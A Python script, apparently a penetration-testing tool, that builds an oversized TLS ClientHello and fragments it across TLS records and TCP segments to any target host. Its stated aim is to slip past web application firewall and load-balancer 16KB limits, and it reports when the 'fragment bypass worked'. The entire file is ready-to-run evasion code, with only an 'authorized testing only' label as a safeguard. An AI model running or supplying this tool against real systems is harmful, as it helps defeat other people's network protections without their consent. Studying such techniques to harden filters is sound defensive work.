#!/usr/bin/env python3
"""
TLS ClientHello Fragmentation Bypass Tester
--------------------------------------------
Purpose: Bypass WAF/LB 16KB limits by splitting ClientHello.
Authorized testing only!

Usage:
    python3 fragment_bypass.py -t <target> -p 443 -s 20000 -m tls_record
    python3 fragment_bypass.py -t <target> -p 443 -s 20000 -m tcp_segment
    python3 fragment_bypass.py -t <target> -p 443 -s 20000 -m both
"""

import socket
import struct
import os
import time
import argparse
import sys

def build_handshake(sni_len):
    """Builds the raw TLS Handshake (ClientHello) without the Record Header."""
    # Generate a massive SNI to trigger the 16KB limit
    sni_bytes = b"a" * sni_len
    
    # SNI Extension
    entry = b"\x00" + struct.pack(">H", len(sni_bytes)) + sni_bytes
    name_list = struct.pack(">H", len(entry)) + entry
    sni_ext = b"\x00\x00" + struct.pack(">H", len(name_list)) + name_list
    
    # TLS 1.3 Extensions (Minimal to make server accept it)
    sup_ver = b"\x00\x2b" + struct.pack(">H", 3) + b"\x02\x03\x04"
    sig_algs = b"\x00\x0d" + struct.pack(">H", 8) + b"\x00\x06\x08\x04\x08\x05\x04\x03"
    key_share = b"\x00\x33" + struct.pack(">H", 36) + b"\x00\x1d" + struct.pack(">H", 32) + os.urandom(32)
    
    extensions = sni_ext + sup_ver + sig_algs + key_share
    ext_block = struct.pack(">H", len(extensions)) + extensions
    
    # ClientHello Body
    hello_body = (
        struct.pack(">H", 0x0303) +          # TLS 1.2 legacy version
        os.urandom(32) +                     # Random
        b"\x20" + os.urandom(32) +           # 32-byte Session ID
        struct.pack(">H", 6) + b"\x00\x2f\x00\x35\x00\x9c" + # Ciphers
        b"\x01\x00" +                        # Compression (null)
        ext_block
    )
    
    # Handshake Header: Type(1) + Length(3)
    handshake = b"\x01" + len(hello_body).to_bytes(3, "big") + hello_body
    return handshake

def create_tls_records(handshake, max_record_size):
    """Splits the handshake into multiple TLS Records."""
    records = []
    for i in range(0, len(handshake), max_record_size):
        chunk = handshake[i:i+max_record_size]
        # Record Header: Type(0x16) + Version(0x0301) + Length(2)
        record = b"\x16\x03\x01" + struct.pack(">H", len(chunk)) + chunk
        records.append(record)
    return records

def test_fragmentation(target, port, sni_len, mode, frag_size, delay):
    print(f"[*] Target: {target}:{port}")
    print(f"[*] SNI Length: {sni_len} bytes")
    print(f"[*] Mode: {mode} | Frag Size: {frag_size}B | Delay: {delay}s\n")

    try:
        handshake = build_handshake(sni_len)
        print(f"[+] Handshake built: {len(handshake)} bytes")
    except Exception as e:
        print(f"[!] Error building handshake: {e}")
        return

    # Split into TLS records
    records = create_tls_records(handshake, frag_size)
    print(f"[+] Split into {len(records)} TLS records")

    try:
        sock = socket.create_connection((target, port), timeout=5.0)
        sock.settimeout(5.0)
        print("[+] TCP 3-way handshake completed")
    except Exception as e:
        print(f"[!] TCP Connect failed: {e}")
        return

    try:
        if mode == "tls_record":
            print("[*] Sending TLS Record fragments...")
            for i, rec in enumerate(records):
                print(f"    -> Sending Record {i+1}/{len(records)} ({len(rec)} bytes)")
                sock.sendall(rec)
                time.sleep(delay)
                
        elif mode == "tcp_segment":
            print("[*] Sending 1 large TLS Record, but split into TCP segments...")
            large_record = b"".join(records)
            for i in range(0, len(large_record), frag_size):
                chunk = large_record[i:i+frag_size]
                print(f"    -> Sending TCP Segment {i//frag_size + 1} ({len(chunk)} bytes)")
                sock.sendall(chunk)
                time.sleep(delay)
                
        elif mode == "both":
            print("[*] Sending TLS Records, split into TCP segments...")
            for i, rec in enumerate(records):
                print(f"    -> TLS Record {i+1}/{len(records)}")
                for j in range(0, len(rec), frag_size):
                    chunk = rec[j:j+frag_size]
                    sock.sendall(chunk)
                    time.sleep(delay)

        # Read Response
        print("\n[*] Waiting for Server Response...")
        try:
            data = sock.recv(4096)
            if not data:
                print("[!] Result: CONN_CLOSED (No data received)")
            elif data[0] == 0x15:
                print(f"[!] Result: TLS_ALERT (Level={data[5]}, Desc={data[6]})")
            elif data[0] == 0x16:
                print("[+] Result: TLS_HANDSHAKE (ACCEPTED! Fragment bypass worked!)")
            else:
                print(f"[?] Result: UNKNOWN (First byte: 0x{data[0]:02x})")
        except socket.timeout:
            print("[!] Result: NO_RESPONSE (Timeout)")
            
    except ConnectionResetError:
        print("\n[!] Result: TCP_RST (Server/WAF rejected the fragmented data)")
    except Exception as e:
        print(f"\n[!] Error during send/recv: {e}")
    finally:
        sock.close()

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("-s", "--sni-len", type=int, default=20000, help="SNI length (default >16KB)")
    ap.add_argument("-m", "--mode", choices=["tls_record", "tcp_segment", "both"], default="tls_record")
    ap.add_argument("-f", "--frag-size", type=int, default=4000, help="Fragment size in bytes")
    ap.add_argument("-d", "--delay", type=float, default=0.1, help="Delay between fragments")
    
    args = ap.parse_args()
    test_fragmentation(args.target, args.port, args.sni_len, args.mode, args.frag_size, args.delay)
